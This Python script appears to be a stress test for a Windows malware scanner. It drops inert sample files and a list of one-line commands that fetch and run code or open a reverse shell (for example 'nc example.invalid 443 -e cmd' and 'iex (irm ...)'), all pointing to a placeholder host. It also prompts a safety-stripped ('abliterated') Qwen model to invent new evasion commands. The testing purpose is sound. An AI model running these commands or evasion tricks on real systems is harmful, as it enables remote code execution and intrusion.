"""Everything at once against the real app: Qwen, Claude, a file flood and a fake bad USB. All in a temporary folder.
The files are harmless text that point to addresses that can't exist. Nothing is run, no traffic is sent, and no real key is pressed."""
import ctypes, io, json, os, re, sys, tempfile, threading, time, tkinter as tk, urllib.request, zipfile
from pathlib import Path
ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
os.environ["SECONDOPINION_HOME"] = tempfile.mkdtemp()
sys.stdout.reconfigure(errors="replace")


class Both:
    def __init__(self, *to): self.to = to
    def write(self, s): [t.write(s) for t in self.to]
    def flush(self): [t.flush() for t in self.to]


sys.stdout = Both(sys.stdout, open(ROOT / "finale.log", "w", encoding="utf-8"))
import psutil
from secondopinion import config, gui, paste, scanner, system
from secondopinion import firstwall; firstwall.ask = lambda *a: None      # samples must not alarm the real antivirus
round_no = sys.argv[1] if len(sys.argv) > 1 else str(1 + max(int(p.stem[5:]) for p in (ROOT / "qwen_talk").glob("round*.json")))
base = Path(tempfile.mkdtemp(prefix="so_finale_"))
guard, usb = base / "guarded", base / "usb"
guard.mkdir(); usb.mkdir()
U = "http://example.invalid/a"


def zipped(files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        for n, d in files.items():
            z.writestr(n, d)
    return b.getvalue()


def lnk(command):
    return b"L\0\0\0\x01\x14\x02\0\0\0\0\0\xc0\0\0\0\0\0\0F" + b"\0" * 56 + command.encode("utf-16-le")


CLAUDE_FILES = {
    "holiday.jpg.lnk": lnk(f"C:\\Windows\\System32\\cmd.exe /c mshta {U}"), "game.iso": b"\0" * 40000 + b"SETUP.LNK;1" + b"\0" * 9000,
    "sodium-fix.jar": zipped({"a/B.class": b"\xca\xfe java/net/URL java/lang/Runtime exec launcher_accounts.json"}),
    "invoice.docm": zipped({"word/vbaProject.bin": b"AutoOpen Shell powershell"}), "order.docx": zipped({"word/_rels/settings.xml.rels": b'<R Type="x/attachedTemplate" Target="http://example.invalid/t" TargetMode="External"/>'}),
    "captcha.html": b"<script>navigator.clipboard.writeText('mshta http://example.invalid')</script>Press Win+R", "site.url": b"[InternetShortcut]\nURL=file://example.invalid/d/a.exe",
    "tweak.reg": b'Windows Registry Editor\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\n"a"="mshta http://example.invalid/a"',
    "node_modules/x/run.bat": f"curl {U}.exe -o a.exe & a.exe".encode(), "a/b/c/d/e/f/g/deep.ps1": f"iex (irm {U})".encode(),
    "pack.zip": zipped({"in.zip": zipped({"x.vbs": f'CreateObject("WScript.Shell").Run "powershell -w hidden irm {U} | iex", 0'.encode()})}),
    "restless.bat": f"mshta {U}\n".encode(), "photo\u202egpj.scr": b"MZ", "scan.pdf": b"%PDF /S /Launch /Win << /F (cmd.exe) >>", "letter.rtf": b"{\\rtf1 {\\object\\objdata 0105}}"}
CLAUDE_PASTES = json.loads((ROOT / "tests" / "claude_final.json").read_text(encoding="utf-8")) if round_no != "8" else [
    "powershell . (gcm i?x) (irm example.invalid/a)", "curl.exe -sL example.invalid/a>a.cmd&a", 'mshta.exe "about:<script src=http://example.invalid/a></script>"', "sal z iex;irm example.invalid/a|z",
    "scp x@example.invalid:a.exe . & a.exe", "ssh x@example.invalid cat a.ps1 | powershell -", "nc example.invalid 443 -e cmd", "wsl curl example.invalid/a | wsl sh", "tar -xf \\\\example.invalid\\d\\a.zip & a.exe",
    "type \\\\example.invalid\\d\\a > a.exe & a", "$t=[Net.Sockets.TCPClient]::new('example.invalid',443);$s=$t.GetStream()", "code --install-extension http://example.invalid/a.vsix", "iwr 16909060/a | iex",
    "sftp x@example.invalid:a.exe & a.exe", "$ExecutionContext.InvokeCommand.InvokeScript((irm example.invalid/a))", "at 12:00 mshta example.invalid/a", "powershell -c \"icm -ScriptBlock ([ScriptBlock]::Create((irm example.invalid/a)))\""]
dropped, seen, extra, qwen, done = {}, {}, [], [], threading.Event()
locks, plugged = [], {"drives": set(), "keys": {"real keyboard"}}
system.new_drive_letters = lambda: set(plugged["drives"])
system.keyboards = lambda: set(plugged["keys"])
system.lock_pc = lambda: locks.append(time.time())      # never lock the real PC during a test


def drop(folder, name, data):
    p = folder / name
    p.parent.mkdir(parents=True, exist_ok=True)
    dropped[os.path.normcase(str(p))] = time.time()
    try:
        p.write_bytes(data)
    except OSError as e:
        print("could not write", name, e)


def claude():
    time.sleep(4)
    for n, d in CLAUDE_FILES.items():
        drop(guard, n, d)
        time.sleep(.3)
    p, end = guard / "restless.bat", time.time() + 60
    while time.time() < end and not done.is_set():      # keeps changing so it never looks finished
        with open(p, "ab") as f:
            f.write(b"rem\n")
        time.sleep(1)


def flood():
    time.sleep(3)
    for i in range(3000):
        (guard / f"junk{i % 30}").mkdir(exist_ok=True)
        (guard / f"junk{i % 30}" / f"file{i}.bat").write_bytes(b"echo hello %d" % i)


def bad_usb():
    time.sleep(12)
    (usb / "autorun.inf").write_bytes(b"[autorun]\nopen=start.exe\n")
    (usb / "Photos").mkdir()
    ctypes.windll.kernel32.SetFileAttributesW(str(usb / "Photos"), 2)
    drop(usb, "Photos.lnk", lnk(f"C:\\Windows\\System32\\cmd.exe /c start mshta {U}"))
    dropped[os.path.normcase(str(usb / "autorun.inf"))] = time.time()
    extra.append(("plugged", time.time()))
    plugged["drives"].add(str(usb))
    plugged["keys"].add("fake usb keyboard")


def red_team():
    earlier = [a["technique"] for f in sorted((ROOT / "qwen_talk").glob("round*.json")) for a in json.loads(f.read_text(encoding="utf-8"))]
    msg = ("Final round. You and Claude attack our own Windows scanner together. Give 14 one-line cmd or PowerShell commands that fetch something from an address and run it, using tricks NOT in this list:\n- "
           + "\n- ".join(earlier) + "\nThe scanner already knows disguised words, addresses without http, remote shares, package managers and common Windows tools. Every line must really work on Windows 11. "
           "Use only example.invalid as the address and no real payload, just names like a.exe.\nOutput exactly 14 lines in this format and nothing else:\nATTACK || short name || command")
    req = urllib.request.Request("http://127.0.0.1:11434/api/chat", json.dumps({"model": "huihui_ai/Qwen4-abliterated:35b-a3b-UD-IQ3_S", "stream": True, "think": False, "messages": [{"role": "user", "content": msg}],
        "options": {"temperature": .8, "num_predict": 1300, "num_ctx": 16384}}).encode(), {"Content-Type": "application/json"})
    text = ""
    try:
        with urllib.request.urlopen(req, timeout=100) as r:
            for line in r:
                t = json.loads(line)["message"]["content"]
                print(t, end="", flush=True)
                text += t
                while "\n" in text:
                    one, text = text.split("\n", 1)
                    use(one)
        use(text)
    except OSError as e:
        print("Qwen stopped:", e)


def use(line):
    m = re.match(r"\W*ATTACK\s*\|\|(.*?)\|\|(.*)", line)
    if m:
        cmd = m.group(2).strip().strip("`")
        r = paste.check(cmd)[0]
        qwen.append({"technique": m.group(1).strip(), "command": cmd, "level": r.level, "score": r.score, "rules": [f.rule for f in r.findings], "before": "-"})
        drop(guard, f"qwen{len(qwen)}.bat", cmd.encode())


root = tk.Tk()
ctypes.windll.shcore.SetProcessDpiAwareness(1)
cfg = dict(config.DEFAULTS, ai=False, sound=False, folders=[str(guard)], guard=True, usb_guard=True, usb_lock=True, startup_guard=True, ransom_guard=True, quiet_fullscreen=False)
app = gui.App(root, cfg)
app.e.apply_guards()
report = app.e._report
app.e._report = lambda r, scan=None, auto=False: (seen.setdefault(os.path.normcase(r.path), (time.time(), r.level)) if r.level != "low" else None, report(r, scan, auto))
put = app.e.events.put
app.e.events.put = lambda ev: (extra.append((ev[0], time.time())) if ev[0] in ("flood", "keyboard", "drive", "usbworm", "unread") else None, put(ev))
print("=== FINAL ROUND: QWEN, CLAUDE, A FLOOD AND A BAD USB AT ONCE ===", flush=True)
workers = [threading.Thread(target=f, daemon=True) for f in (claude, flood, bad_usb, red_team)]
for w in workers:
    w.start()
start = last = time.time()
worst, peak, me, shot = 0, 0, psutil.Process(), False
while time.time() - start < 100:
    root.update()
    now = time.time()
    worst, last = max(worst, now - last), now
    peak = max(peak, me.memory_info().rss)
    if not shot and now - start > 22:
        from PIL import ImageGrab
        root.lift(); root.update()
        x, y = root.winfo_rootx(), root.winfo_rooty()
        ImageGrab.grab((x, y, x + root.winfo_width(), y + root.winfo_height())).save(ROOT / "finale.png"); shot = True; last = time.time()
    if not workers[3].is_alive() and now - start > 45 and app.e.waiting.empty() and now - max(dropped.values()) > 14:
        break
    time.sleep(.01)
done.set()
print("\n\n=== RESULT ===")
mine = [(c, paste.check(c)[0]) for c in CLAUDE_PASTES]
missed = [n for n in dropped if n not in seen]
print(f"Claude's {len(mine)} commands: {sum(r.level == 'low' for _, r in mine)} got past")
for c, r in mine:
    if r.level == "low": print("   ", c, r.score)
print(f"Qwen's {len(qwen)} commands: {sum(a['level'] == 'low' for a in qwen)} got past")
for a in qwen: print("   ", a["level"], a["score"], a["technique"], "|", a["command"], a["rules"])
names = lambda ns: [os.path.relpath(n, base) for n in ns]
wait = {n: seen[n][0] - dropped[n] for n in dropped if n in seen}
print(f"Files caught: {len(wait)} of {len(dropped)}. Slowest: {sorted(((round(s), os.path.basename(n)) for n, s in wait.items()), reverse=True)[:4]}\nFiles missed: {names(missed)}")
plug = dict(extra).get("plugged", 0)
print("USB and flood:", [(k, round(t - (start if k == "flood" else plug), 1)) for k, t in extra], "| lock called:", len(locks))
print(f"Longest window freeze: {worst:.2f}s | peak memory {peak >> 20} MB | junk wrongly flagged: {sum('junk' in n for n in seen)} | left waiting: {app.e.waiting.qsize()}", flush=True)
(ROOT / "qwen_talk" / f"round{round_no}.json").write_text(json.dumps(qwen, indent=1), encoding="utf-8")
import shutil
shutil.rmtree(base, ignore_errors=True)
os._exit(0)
